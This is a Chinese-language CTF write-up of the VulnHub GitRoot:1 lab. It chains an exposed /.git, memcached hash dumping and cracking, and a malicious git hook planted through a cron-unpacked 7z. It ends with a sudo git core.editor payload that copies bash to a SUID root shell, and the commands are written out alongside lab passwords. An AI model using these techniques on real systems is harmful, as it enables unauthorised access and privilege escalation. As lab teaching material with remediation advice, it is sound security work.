# GitRoot:1 — VulnHub Writeup

- 靶機 / Target: GitRoot:1 (VulnHub, by RecursiveNULL；`GitRoot.ova`, MD5 `0d7910629ab3b59fbd5c267d7152fd0a`)
- 類型: Boot-to-Root，中階（主題：git 歷史外洩、memcached、連鎖提權）
- 報告日期: 2026-12

> **實機重現**：本報告每一步都在本機實際把靶機跑起來、逐步擷取真實輸出（終端機截圖為實跑渲染，非示意）。實跑環境為 **VirtualBox 7.2.6 + Host-Only 隔離網路**，靶機 `192.168.56.103`、攻擊端（Windows 本機）`192.168.56.1`；兩個 flag 與各步結果皆為真實取得。

---

## 0. 摘要 (Summary)

本報告記錄對 GitRoot:1 靶機的滲透測試全程，攻擊鏈如下：

1. **掃描**：nmap 找 IP 與服務（SSH 22、HTTP 80、memcached 11211）
2. **Web 與虛擬主機列舉**：首頁洩漏網域 `gitroot.vuln` → ffuf 爆 vhost → 找到 `repo.gitroot.vuln`，且暴露 `/.git`
3. **還原 `/.git` 取得憑證**：GitTools 還原原始碼 → 從 git 歷史挖出 memcached 的 SASL 憑證
4. **掠奪 memcached**：用 SASL 登入 dump 出三組密碼 SHA1 雜湊 → rockyou 破解出 pablo 密碼
5. **取得立足點**：SSH 以 pablo 登入 → 拿到 `user.txt`
6. **提權 pablo → beth**：`/opt/auth` 的 git 歷史殘留 `strcmp()` 明文密碼
7. **提權 beth → jen**：丟一個夾帶 `post-commit` hook 的 7z，jen 的 cron 解壓後以 jen 身分執行 → 偷到 `.viminfo`，其 vim 搜尋歷史洩漏 jen 密碼
8. **提權 jen → root**：`sudo git`（GTFOBins）執行任意命令 → 拿到 `root.txt`

最終取得 user flag 與 root flag 兩個 flag。

> 這台的主軸是「**git 的每個環節都可能洩密或變成執行點**」：`/.git` 外洩、歷史殘留明文、hooks 可被植入、`sudo git` 等於 `sudo shell`。一條鏈走下來剛好把 git 的四種風險全踩一遍。

---

## 1. 環境設定 (Environment Setup)

| 類別 | 設定 |
|---|---|
| Hypervisor | VirtualBox 7.2.6（Host-Only 隔離網路，不對外） |
| 攻擊端 | Windows 本機 + nmap / ffuf / curl / git / python(paramiko) |
| 靶機 | GitRoot:1（`GitRoot.ova`，VirtualBox 6.1.8 匯出） |
| 網路 | VirtualBox Host-Only（`192.168.56.0/24`，內建 DHCP） |
| 攻擊端 IP | `192.168.56.1` |
| 靶機 IP | `192.168.56.103` |

### 1.1 驗證、匯入與開機
指令：
```bash
# 1) 先驗 MD5，確認 OVA 沒被竄改
md5sum GitRoot.ova
# 0d7910629ab3b59fbd5c267d7152fd0a  GitRoot.ova

# 2) 匯入 VirtualBox，設為隔離的 Host-Only 網路後開機
VBoxManage import GitRoot.ova --vsys 0 --vmname GitRoot-lab
VBoxManage modifyvm GitRoot-lab --nic1 hostonly \
  --hostonlyadapter1 "VirtualBox Host-Only Ethernet Adapter" --nic2 none
VBoxManage startvm GitRoot-lab --type headless
```

靶機開機後會在 console 直接印出自己的 IP：

![靶機 console 實拍：印出 IP](images/run_02_console.png)

> ### 備註：隊友原始環境（QEMU/KVM）遇到的坑隊友在 Linux 主機上原要用 VirtualBox，但主機開了 **UEFI Secure Boot**，未簽章的核心模組 `vboxdrv` 被拒載（`Key was rejected by service`；`mokutil --test-key` 顯示金鑰 `is not enrolled`），只好改用 QEMU/KVM（`qemu-img convert` + `virt-install`；KVM 模組由發行商簽章、Secure Boot 下可載）。但 QEMU 下網卡名從 `enp0s3` 變成 `ens3`，而靶機 `/etc/network/interfaces` 把 DHCP 綁死在 `enp0s3`，導致拿不到 IP（console 顯示 `IP ADDRESS IS 127.0.0.1`）；需離線掛載磁碟、寫一個 systemd `.link` 用 MAC 把網卡改名回 `enp0s3` 才會通。<br>**本份報告改用 Windows + VirtualBox：因為 OVA 本就是 VirtualBox 匯出，網卡名相符，不會遇到上述問題。**

---

## 2. 網路掃描 (Network Scanning)

### 2.1 找出靶機 IP
攻擊端在 Host-Only 網段（`192.168.56.1`），用 `nmap -sn` 掃出存活的靶機：指令：
```bash
nmap -sn 192.168.56.101-254      # 掃 Host-Only 網段上活著的主機
```

![攻擊端 IP 與靶機探測](images/run_01_discovery.png)

#### 靶機 IP：`192.168.56.103`

### 2.2 Port / 服務掃描 (nmap)
指令：
```bash
# -A 開啟版本/腳本偵測（先鎖定對外的三個埠）
nmap -A -p 22,80,11211 192.168.56.103 -oN nmap.txt
```

![nmap 服務掃描結果](images/run_03_nmap.png)

### 開放服務分析

| Port | 服務 | 用途 / 下手點 |
|---|---|---|
| 22 | SSH (OpenSSH 7.9p1) | 最後各使用者登入用 |
| 80 | HTTP (Apache 2.4.38，標題 "Hey Jen") | Web 列舉起點 ⭐ |
| 11211 | memcached | 後面用來 dump 密碼雜湊；注意是否對外、是否要認證 |

**觀察**：標題「Hey Jen」與後面出現的使用者 jen 呼應；memcached（11211）直接對外開放是個醒目的暴露面，先記著。

> ### memcached 是什麼？為什麼開在外面危險？memcached 是把資料放在記憶體裡的「快取」服務，網站常拿它暫存查詢結果、session 等，追求的是「快」。<br>它**預設沒有認證、也不該被放到公開網路**。一旦對外，任何人都能連上去讀寫快取內容；歷史上更被大量濫用於 UDP 反射放大 DDoS。<br>這台雖然有設 SASL 認證（見第 5 章），但「埠口對外可達」本身就是設計上的風險。

#### <span style="color:#e67e22">關鍵漏洞</span>：memcached（11211）對攻擊端可達。快取服務應只綁定 `127.0.0.1` 或內網，並擋在防火牆後，不該出現在對外掃描結果裡。

---

## 3. Web 與虛擬主機列舉 (Web & Vhost Enumeration)

![網路、服務與 vhost 關係](images/vhost_map.png)

### 3.1 首頁偵察
指令：
```bash
curl -s http://192.168.56.103/
```
輸出：首頁以「給 Jen 的留言」洩漏了子網域 `wp.gitroot.vuln`，據此推出基底網域為 **`gitroot.vuln`**。

### 3.2 爆虛擬主機 (vhost)
name-based 虛擬主機是靠 HTTP 的 `Host` 標頭分站的。未知 Host 會被導到預設頁（大小 191），`wp`/`repo` 則回不同大小 → 用 ffuf 以 `-fs 191` 濾掉預設頁、`-fc 400` 濾掉畸形 Host：指令：
```bash
# 本機實跑用 ffuf（免改 /etc/hosts，直接打 IP + Host 標頭）
ffuf -u http://192.168.56.103/ -H "Host: FUZZ.gitroot.vuln" \
     -w big.txt -fs 191 -fc 400
# 等效的 gobuster 寫法：
# gobuster vhost -u http://gitroot.vuln --append-domain -w big.txt --exclude-length 191
```

![curl 首頁 + ffuf 爆 vhost](images/run_04_web.png)

> ### 疑問：什麼是虛擬主機 (vhost)？為什麼要爆它？一台伺服器、同一個 IP，可以靠 HTTP 的 **`Host` 標頭**同時服務很多個網站（`wp.`、`repo.`…）。你用 IP 直接連只會看到預設站，看不到其他「隱藏的」子站。<br>**vhost 爆破**就是拿字典一個個改 `Host` 標頭去問伺服器「有沒有這個子站？」，藉回應大小/狀態碼的差異找出沒公開連結的站台——這裡就挖出了關鍵的 `repo.gitroot.vuln`。

### 3.3 偵察 repo.gitroot.vuln
`repo.gitroot.vuln` 是一個「程式碼倉儲」小站，前端是 `get.php` / `set.php`（其實是 memcached 的操作介面）。再測它有沒有把 `.git` 放出來：指令：
```bash
curl -s --resolve repo.gitroot.vuln:80:192.168.56.103 http://repo.gitroot.vuln/.git/HEAD
# ref: refs/heads/master   → .git 對外可讀！
```

`.git/HEAD` 讀得到 → 整個 `.git` 版控目錄被連同網站一起部署、對外可讀。

#### <span style="color:#e67e22">關鍵漏洞</span>：Web 根目錄暴露 `/.git`。這等於把整份原始碼與**完整修改歷史**公開，攻擊者可離線還原出所有檔案的每一個版本。

---

## 4. 還原 `/.git` 並取得憑證 (Dump `/.git` & Recover Credentials)

### 4.1 用 GitTools 還原 repo
指令：
```bash
# gitdumper 會把對外可讀的 .git 物件逐一抓回本機（用 .curlrc 讓網域解析到 IP）
git clone https://github.com/internetwache/GitTools.git
bash GitTools/Dumper/gitdumper.sh http://repo.gitroot.vuln/.git/ loot_repo
cd loot_repo && git checkout -- . && git log --all --oneline
```

![GitTools 還原 /.git、git log、SASL 憑證](images/run_05_gitdump.png)

還原出的檔案：`get.php`、`set.php`、`stats.php`、`index.php`、`pablo_HELP.txt`，以及一個 **SHA256 命名**的檔案，內容是三個 memcached 的 key 名稱（`pablo_S3cret_P@ss` / `beth_S3cret_P@ss` / `jen_S3cret_P@ss`）。

### 4.2 從 git 歷史挖出 SASL 憑證
目前 commit 版本的 PHP 已把帳密「消毒」成佔位字串 `setSaslAuthData("USERNAME","PASSWORD")`，但 **git 歷史**還留著真正的值：指令：
```bash
git log --all -p -- get.php set.php | grep -i setSaslAuthData
# -  $gitmem->setSaslAuthData("pablo@gitroot", "ihjedpvqfe");
```

#### memcached SASL 憑證：`pablo@gitroot` / `ihjedpvqfe`

> ### 疑問：程式碼都把密碼改成 PASSWORD 了，為什麼還會外洩？git 的本質是「**記錄每一次改動**」。你把密碼從 `ihjedpvqfe` 改成 `PASSWORD` 再 commit，只是「新增了一個把它蓋掉的版本」，**舊版本連同舊密碼仍完整保留在歷史裡**（`git log -p`、`git show <舊commit>` 都看得到）。<br>所以「事後消毒原始碼」對已經 commit 進去的機密毫無用處——正確做法是**輪替（換掉）那組憑證**，並用 `git filter-repo` / BFG 重寫歷史把它徹底移除。

#### <span style="color:#e67e22">關鍵漏洞</span>：機密被 commit 進 git 歷史。即使最新版已移除，歷史中的舊值仍可被完整還原。

---

## 5. 掠奪 memcached → SHA1 雜湊 → 破解 pablo (Loot memcached)

### 5.1 為什麼要寫腳本，不能直接列舉？
這台的 memcached（1.5.x）**強制 SASL 認證**，且 `cachedump`（列出所有 key 的除錯指令）已被停用，所以**無法列舉**有哪些 key。但第 4 章還原出的檔案已經給了我們 key 名稱，於是直接「指名拿取」即可。

`scripts/memcached_dump.py` 以 memcached 的**二進位協定 + SASL PLAIN** 登入，再逐一 `get` 那三個 key，取回的值是密碼的 SHA1 雜湊：指令：
```bash
python3 scripts/memcached_dump.py 192.168.56.103
```

![memcached SASL dump 取三組 SHA1](images/run_06_memcached.png)

### 5.2 破解 SHA1（rockyou）
指令：
```bash
python3 scripts/crack_sha1.py rockyou.txt      # 對每個字典字做 SHA1 比對
```

![rockyou 破解 pablo](images/run_07_crack.png)

三組裡只有 **pablo** 的雜湊落在 rockyou 字典內（beth、jen 的密碼會在後面的鏈節另外取得，不靠字典）。

#### pablo：`mastergitar`

> ### 疑問：raw SHA1 存密碼有什麼問題？這裡的雜湊是「**未加鹽（unsalted）的 raw SHA1**」，有兩個致命點：<br>
> - **沒有鹽**：相同密碼永遠得到相同雜湊，可直接比對字典/彩虹表，也看得出誰和誰同密碼。<br>
> - **速度太快**：SHA1 設計成「算得快」，GPU 一秒可試數十億個，弱密碼瞬間被爆。<br>存密碼應使用**慢雜湊**（bcrypt / scrypt / Argon2）並加鹽，讓每次嘗試的成本高到無法大量暴力破解。

#### <span style="color:#e67e22">關鍵漏洞</span>：以未加鹽的 raw SHA1 儲存密碼 + 使用字典內的弱密碼，導致離線破解可行。

---

## 6. 取得立足點 — user.txt (Initial Foothold)

用破出的 pablo 密碼 SSH 登入：指令：
```bash
sshpass -p 'mastergitar' ssh pablo@192.168.56.103 'id; cat /home/pablo/user.txt'
```

![SSH 以 pablo 登入、取得 user.txt](images/run_08_user.png)

#### 第一個 flag → `user.txt = 8a81007ea736a2b8a72a624672c375f9ac707b5e`

> #### 這個 flag 代表什麼boot-to-root CTF 裡：
> - **user.txt** = 證明拿到一般使用者層級存取（第一階段攻破）
> - **root.txt** = 證明拿到完整 root（最終目標）

---

## 7. 權限提升：pablo → beth (git 歷史殘留密碼)

`/opt/auth` 是一個 C 專案（擁有者 beth），`main.c` 用 `strcmp()` 比對密碼，但目前版本已被消毒成 `"PASSWORD"`。這個 repo 有數百個 commit；掃遍所有 git 物件就能撈出歷史中殘留的真密碼：指令：
```bash
find / -name .git -type d 2>/dev/null          # → /opt/auth/.git（beth）
cd /opt/auth
# 列出所有物件，逐一 cat-file 撈出 strcmp 那行，排除被消毒的 PASSWORD
for o in $(git rev-list --all --objects | awk '{print $1}'); do
  git cat-file -p "$o" 2>/dev/null | grep 'strcmp(pass'
done | grep -v PASSWORD | sort -u
```

![pablo → beth：掃 git 物件撈出密碼](images/run_09_beth.png)

#### beth：`r3vpdmspqdb`（`sshpass -p 'r3vpdmspqdb' ssh beth@192.168.56.103` 登入成功，uid=1001）

#### <span style="color:#e67e22">關鍵漏洞</span>：又一次「git 歷史殘留明文密碼」。把密碼硬寫在原始碼、再靠事後消毒掩蓋，歷史物件仍可被 `git cat-file` 全數取回。

---

## 8. 權限提升：beth → jen (7z 夾帶 post-commit hook)

### 8.1 找到 jen 的 cron 與投放點
jen 有一個每分鐘執行的 cron，會把丟進她**全域可寫**目錄 `~/public/repos/`（`drwx-wx-wx`）的 7z 檔解壓進一個 git repo 並 commit。腳本 `/home/jen/private/add.sh`（事後以 root 讀得）內容：
```bash
# jen crontab:  * * * * * /home/jen/private/add.sh
rm -rf /home/jen/private/repo/.git/
cd /home/jen/private/repo/
git init
7za x -aos -o/home/jen/private/repo/ ~jen/public/repos/*
git add .
git commit --allow-empty -m "Thanks beth!"
rm -f /home/jen/public/repos/*
```

### 8.2 漏洞點：壓縮檔被解壓「覆蓋」到剛建好的 repo 上
關鍵在於 `7za x` 把壓縮檔解到**剛 `git init` 出來的 repo 目錄**。如果壓縮檔本身帶了 `.git/hooks/post-commit`，就會覆蓋進去；接著那行 `git commit` 一跑，**就會以 jen 的身分執行這個 hook**。

![beth → jen：7z post-commit hook 機制](images/beth_to_jen_7z.png)

> ### 疑問：為什麼「解壓一個壓縮檔」會變成執行程式碼？解壓本身不會執行；**真正執行的是後面那行 `git commit`**。<br>git 有「hooks」機制：在特定事件（如 commit 完成＝`post-commit`）會自動執行 `.git/hooks/` 下對應名稱的腳本。平常這是開發者自己的自動化（跑測試、通知…）。<br>這裡的漏洞是：解壓的來源不受信任、又正好解到帶 `.git/` 的位置，於是攻擊者能「塞一個自己的 hook 進去」，讓隨後由 jen 執行的 `git commit` 幫忙跑它。

### 8.3 以 beth 投放並收成
用 `scripts/beth_to_jen_7z.sh`：建一個含 `.git/hooks/post-commit`（內容為 `id > /tmp/jen_proof；複製 jen 的 ~/.viminfo`）的 7z，丟進 `~jen/public/repos/`，等 cron 觸發後讀結果。jen 的 vim **搜尋字串歷史**洩漏了她的密碼：指令：
```bash
bash scripts/beth_to_jen_7z.sh        # 以 beth 投放；等 ~60 秒 cron
# 之後：cat /tmp/jen_proof ; grep 'Search String' -A2 /tmp/jen_viminfo
```

![beth → jen：hook 以 jen 執行、.viminfo 洩密](images/run_10_jen.png)

因為 `sshd_config` 設了 `PubkeyAuthentication no`，用密碼登入：`sshpass -p 'binzpbeocnexoe' ssh jen@192.168.56.103`。

#### jen：`binzpbeocnexoe`

#### <span style="color:#e67e22">關鍵漏洞</span>：
- 高權限 cron 解壓「不受信任的壓縮檔」並進 git repo → 可被植入 hook 達成以他人身分執行程式碼（world-writable 投放目錄 + 特權排程 + 解壓未驗證內容）。
- `.viminfo` 留存了編輯/搜尋歷史，使用者曾把密碼貼進搜尋列，等於把密碼寫進檔案。

---

## 9. 權限提升：jen → root (sudo git) — root.txt

### 9.1 檢查 sudo 權限
`echo binzpbeocnexoe | sudo -S -l` → `jen` 可用 root 跑 `(ALL) /usr/bin/git`。依 GTFOBins，`sudo git` 可被濫用成任意命令執行。

> ### 疑問：為什麼 `sudo git` 幾乎等於 `sudo bash`？很多「看起來人畜無害」的指令其實能跑外部程式，git 尤甚：<br>
> - **pager**：`git -p help ...` 會用 `less` 之類分頁器開內容，在分頁器裡打 `!/bin/sh` 就會以 root 開一個 shell。<br>
> - **editor**：`git config -e` 會啟動編輯器；把 `core.editor` 指成任意命令，git 就會以 root 執行它。<br>
> - **hooks**：commit 時會跑 `.git/hooks/` 的腳本。<br>只要一個指令能「叫出另一個程式」，把它交給 sudo 就等於把 root 交出去。這就是 **GTFOBins** 收錄的那類提權手法。

### 9.2 非互動式提權
互動式的標準路徑是 `sudo git -p help config` 然後輸入 `!/bin/sh`。這裡用 `core.editor`（`git config -e` 會以 root 啟動它）做成非互動式，用 `scripts/jen_to_root.sh`：指令：
```bash
PAY='cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash; cat /root/root.txt > /tmp/root_flag.txt; chmod 644 /tmp/root_flag.txt'
echo binzpbeocnexoe | sudo -S git -c "core.editor=sh -c '$PAY' #" config -e --global
/tmp/rootbash -p -c 'id; cat /root/root.txt'      # euid=0(root)
```

![jen → root：sudo git 提權、root.txt](images/run_11_root.png)

#### 最終 flag → `root.txt = 734ae32be131cd0681f86c03858f4f587a3c69ce`

#### <span style="color:#e67e22">關鍵漏洞</span>：`sudo` 授權給功能過強的 `git`。git 可透過 pager / editor / hooks 執行外部程式，因此 `sudo git` 等同於給 root shell，違反最小權限原則。

---

## 10. 憑證 / flag 總表 (Credential & Flag Summary)

| 階段 | 憑證 / 值 | 來源 |
|---|---|---|
| memcached SASL | `pablo@gitroot : ihjedpvqfe` | repo.gitroot.vuln 的 git 歷史 |
| pablo (SSH) | `mastergitar` | memcached SHA1 `9ebc63a5…` → rockyou 破解 |
| beth (SSH) | `r3vpdmspqdb` | `/opt/auth` git 歷史 `strcmp()` |
| jen (SSH) | `binzpbeocnexoe` | jen `.viminfo` 搜尋歷史 |
| root | `sudo /usr/bin/git` → GTFOBins | — |
| **user.txt** | `8a81007ea736a2b8a72a624672c375f9ac707b5e` | /home/pablo |
| **root.txt** | `734ae32be131cd0681f86c03858f4f587a3c69ce` | /root |

---

## 11. 完整攻擊鏈流程圖 (Attack Chain)

![GitRoot:1 攻擊鏈](images/attack_chain.png)

<sub>流程圖；GitHub 亦會渲染下方 Mermaid 原始碼。</sub>

```mermaid
flowchart TD
    A["nmap：22 SSH / 80 HTTP / 11211 memcached"] --> B["Web 首頁洩漏網域 gitroot.vuln"]
    B --> C["ffuf vhost → repo.gitroot.vuln"]
    C --> D["repo 暴露 /.git → GitTools 還原原始碼"]
    D --> E["git 歷史挖出 memcached SASL 憑證<br/>pablo@gitroot / ihjedpvqfe"]
    E --> F["memcached SASL 登入 → dump 三組 SHA1 雜湊"]
    F --> G["rockyou 破解 → pablo：mastergitar"]
    G --> H["SSH 以 pablo 登入 → user.txt"]
    H --> I["/opt/auth git 歷史殘留 strcmp → beth：r3vpdmspqdb"]
    I --> J["丟入含 post-commit hook 的 7z<br/>jen 的 cron 解壓後以 jen 執行"]
    J --> K[".viminfo 搜尋歷史洩漏 → jen：binzpbeocnexoe"]
    K --> L["sudo git（GTFOBins）→ root"]
    L --> M["取得 root.txt"]
```

---

## 12. 修補建議 (Remediation)

| 弱點 | 修補建議 |
|---|---|
| Web 暴露 `/.git` | 禁止對外提供 `.git/`（Web server deny 規則）；部署用匯出乾淨檔案，不要把版控目錄放上線 |
| 機密進 git 歷史 | 立即**輪替**該憑證；用 `git filter-repo` / BFG 重寫歷史徹底移除；建立 pre-commit secret 掃描機制 |
| memcached 對外 + 弱認證 | 以 `-l` 綁定 `127.0.0.1`/內網、擋在防火牆後；以 `-S` 啟用 SASL 並用強密碼；官方明言不可對外 |
| 未加鹽 raw SHA1 存密碼 | 改用加鹽的慢雜湊（優先 Argon2id，或 bcrypt / scrypt / PBKDF2）；強制強密碼政策 |
| 特權 cron 解壓不受信任壓縮檔 | 不要在特權排程處理使用者可寫目錄的內容；解壓前驗證來源與路徑、禁止覆蓋 `.git/`；投放目錄不要 world-writable |
| git hooks 被植入 | 對外來 repo/壓縮檔以 `core.hooksPath` 指向受控目錄或停用 hooks；隔離解壓環境 |
| `.viminfo` / shell 歷史洩密 | 不要把密碼貼進編輯器/命令列；清理歷史檔；機密改用密碼管理器與環境變數 |
| `sudo git`（過寬 sudo） | 移除對 git 這類可執行外部程式之指令的 sudo 授權；遵循最小權限，必要時以嚴格包裝器限制子命令 |

---

## Reference (參考來源)

**靶機與工具**
- VulnHub: GitRoot:1（作者 RecursiveNULL，2020-06-03）— https://www.vulnhub.com/entry/gitroot-1,488/
- internetwache/GitTools（gitdumper / extractor）— https://github.com/internetwache/GitTools
- GTFOBins: git（`gtfobins.github.io` 現會轉址到 `.org`）— https://gtfobins.org/gtfobins/git/

**弱點與防禦（對應各章）**
- 暴露 `.git`：CWE-527 Exposure of Version-Control Repository — https://cwe.mitre.org/data/definitions/527.html
- git 歷史機密清除：GitHub Docs「Removing sensitive data」— https://docs.github.com/en/authentication/keeping-your-account-and-data-secure/removing-sensitive-data-from-a-repository ；git-filter-repo — https://github.com/newren/git-filter-repo ；BFG — https://rtyley.github.io/bfg-repo-cleaner/
- memcached 強化：SASLHowto — https://github.com/memcached/memcached/wiki/SASLHowto ；ConfiguringServer — https://github.com/memcached/memcached/wiki/ConfiguringServer
- 密碼儲存：OWASP Password Storage Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html ；CWE-759 無鹽雜湊 — https://cwe.mitre.org/data/definitions/759.html
- git hooks：Git 官方 githooks — https://git-scm.com/docs/githooks
- shell / 編輯器歷史洩密：MITRE ATT&CK T1552.003 — https://attack.mitre.org/techniques/T1552/003/
